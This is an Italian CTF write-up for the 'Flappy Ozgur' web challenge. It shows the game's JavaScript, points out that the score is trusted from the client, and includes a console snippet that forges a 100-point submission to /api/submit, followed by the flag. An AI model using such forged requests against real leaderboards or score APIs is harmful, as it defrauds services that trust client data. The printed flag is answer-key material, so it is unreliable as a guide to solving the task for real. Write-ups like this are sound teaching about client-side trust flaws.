# Flappy Ozgur

**Competizione:** StarHackademINT 2026 <br>
**Categoria:** Web

<img src="challenge.png">

---

## Soluzione

La challenge consiste in un piccolo gioco in stile **Flappy Bird**. Analizzando il file `game.js`, posso ricostruire il funzionamento del sistema e capire come viene determinato il punteggio.

```javascript
const game = document.getElementById("game");
const player = document.getElementById("player");
const score_display = document.getElementById("score");

let gameRunning = false;

let birdY = 250;
let velocity = 0;

let gravity = 0.5;
let jump = -8;

let pipes = [];
let pipeIndex = 0;

let pipeTimeout;
let pipeVelocity = 2;
let pipeAcceleration = .005; // Acceleration per frame

let score = 0;

let passedPipes = [];
let hasSubmitted = false;

const heights = ["low","mid","high","mid"];
const heightValues = {
    low: 400,
    mid: 250,
    high: 100
};

document.addEventListener("keydown", () => {
    if(!gameRunning) return;
    velocity = jump;
});

function createPipe(){
    const heightType = heights[pipeIndex % heights.length];
    const topHeight = heightValues[heightType];

    pipeIndex++;

    const gap = 150;

    const topPipe = document.createElement("div");
    topPipe.className = "pipe";
    topPipe.style.height = topHeight + "px";
    topPipe.style.left = "400px";
    topPipe.style.top = "0px";

    const bottomPipe = document.createElement("div");
    bottomPipe.className = "pipe";
    bottomPipe.style.height = (600 - topHeight - gap) + "px";
    bottomPipe.style.left = "400px";
    bottomPipe.style.bottom = "0px";

    game.appendChild(topPipe);
    game.appendChild(bottomPipe);

    pipes.push({
        x:400,
        top:topPipe,
        bottom:bottomPipe,
        heightType,
        passed:false
    });
}

function update(){
    if (!gameRunning) return;

    velocity += gravity;
    birdY += velocity;

    player.style.top = birdY + "px";

    if(birdY < 0 || birdY > 570){
        gameOver();
    }

    pipeVelocity += pipeAcceleration

    pipes.forEach(pipe=>{
        // Movement
        pipe.x -= pipeVelocity;

        pipe.top.style.left = pipe.x + "px";
        pipe.bottom.style.left = pipe.x + "px";

        // Score detection
        if(!pipe.passed && pipe.x < 80){
            pipe.passed = true;
            score++;

            score_display.innerText = score;

            passedPipes.push({
                height:pipe.heightType
            });
        }

        // Cleanup
        if(pipe.x < -60){
            pipe.top.remove();
            pipe.bottom.remove();
        }

        // Collisions
        const birdRect = player.getBoundingClientRect();
        const topRect = pipe.top.getBoundingClientRect();
        const bottomRect = pipe.bottom.getBoundingClientRect();

        if(
            birdRect.left < topRect.right &&
            birdRect.right > topRect.left &&
            birdRect.top < topRect.bottom
        ){
            gameOver();
        }

        if(
            birdRect.left < bottomRect.right &&
            birdRect.right > bottomRect.left &&
            birdRect.bottom > bottomRect.top
        ){
            gameOver();
        }

    });

}

function schedulePipe(){
    if(!gameRunning) return;

    createPipe();

    let delay = 3000;
    delay = Math.max(700, delay - pipeVelocity * 300);

    pipeTimeout = setTimeout(schedulePipe, delay);
}

let gameLoop;
let pipeLoop;

function startGame(){
    if(gameRunning) return;

    document.getElementById("gameOverModal").classList.add("hidden");

    resetGame();

    gameRunning = true;

    gameLoop = setInterval(update, 20);
    schedulePipe();
}

function stopGame(){
    gameRunning = false;

    clearInterval(gameLoop);
    clearTimeout(pipeTimeout);
}

function resetGame(){
    birdY = 250;
    velocity = 0;
    score = 0;
    pipeVelocity = 2;
    pipeIndex = 0;
    hasSubmitted = false;

    passedPipes = [];

    score_display.innerText = 0;

    pipes.forEach(p=>{
        p.top.remove();
        p.bottom.remove();
    });

    pipes = [];

    player.style.top = birdY + "px";
}

function gameOver(){
    if(!gameRunning) return;

    stopGame();

    document.getElementById("gameOverModal").classList.remove("hidden");
}

function loadLeaderboard() {
    fetch("/api/leaderboard")
        .then(r => r.json())
        .then(data => {
            const board = document.getElementById("leaderboard");
            board.innerHTML = "";

            const header = document.createElement("tr");
            header.innerHTML = "<th>Username</th><th>Score</th>";
            board.appendChild(header);

            data.forEach(x => {
                const tr = document.createElement("tr");

                const name = document.createElement("td");
                name.textContent = x.name;

                const score = document.createElement("td");
                score.textContent = x.score;

                tr.appendChild(name);
                tr.appendChild(score);

                board.appendChild(tr);
            });
        });
}

loadLeaderboard();

document.getElementById("start").onclick = () => {
    document.getElementById("startModal").classList.add("hidden");
    startGame();
};

document.getElementById("submitScore").onclick = () => {
    if (hasSubmitted) return;
    hasSubmitted = true;

    const name = document.getElementById("playerName").value || "HRTC";

    fetch("/api/submit",{
        method:"POST",
        headers:{
            "Content-Type":"application/json"
        },
        body:JSON.stringify({
            name,
            score,
            pipes:passedPipes
        })
    }).then(() => {
        loadLeaderboard();
    });

};
```

Il client invia al backend una richiesta `POST` verso `/api/submit` contenente un payload JSON con tre campi:

- `name`: il nome del giocatore;
- `score`: il punteggio ottenuto;
- `pipes`: l'elenco delle pipe superate.

La parte interessante del codice è la gestione del punteggio:

```javascript
if(!pipe.passed && pipe.x < 80){
    pipe.passed = true;
    score++;

    score_display.innerText = score;

    passedPipes.push({ height: pipe.heightType });
}
```

Ogni volta che una pipe viene superata, la variabile `score` viene incrementata di uno e le caratteristiche della pipe vengono aggiunte all'array `passedPipes`.

Quando il giocatore decide di inviare il punteggio, il client costruisce quindi una richiesta come questa:

```javascript
fetch("/api/submit", {
    method: "POST",
    headers: { "Content-Type": "application/json" }, body: JSON.stringify({
        name, score, pipes: passedPipes
    })
});
```

Il punteggio e le pipe vengono determinati completamente dal client e inviati direttamente al server.

Non è quindi necessario giocare realmente fino a raggiungere 100 punti, a condizione che il backend non verifichi che il valore di score corrisponda effettivamente alle pipe inviate o che il punteggio sia stato ottenuto attraverso una normale partita.

Possiamo quindi costruire manualmente una richiesta POST, impostando direttamente:

score = 100

e fornendo un array pipes coerente con il formato atteso dal server.

Per generare rapidamente 100 pipe, possiamo utilizzare il pattern già presente nel gioco:

["low", "mid", "high", "mid"]

ottenendo quindi:

```javascript
(() => {
    const myPipes = [];

    for (let i = 0; i < 100; i++) {
        myPipes.push({
            height: heights[i % heights.length]
        });
    }

    fetch('/api/submit', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            name: 'bot',
            score: 100,
            pipes: myPipes
        })
    })
    .then(r => r.json())
    .then(console.log);
})();
```

In questo modo bypasso completamente il normale svolgimento del gioco, invece di ottenere realmente 100 punti superando le pipe, invio direttamente al backend un payload che dichiara di aver raggiunto quel punteggio.

Il server accetta il valore e ci restituisce la flag:

<img src="flag.png">

---

## Flag

```
Star{V1ct0ry_r0y473!}
```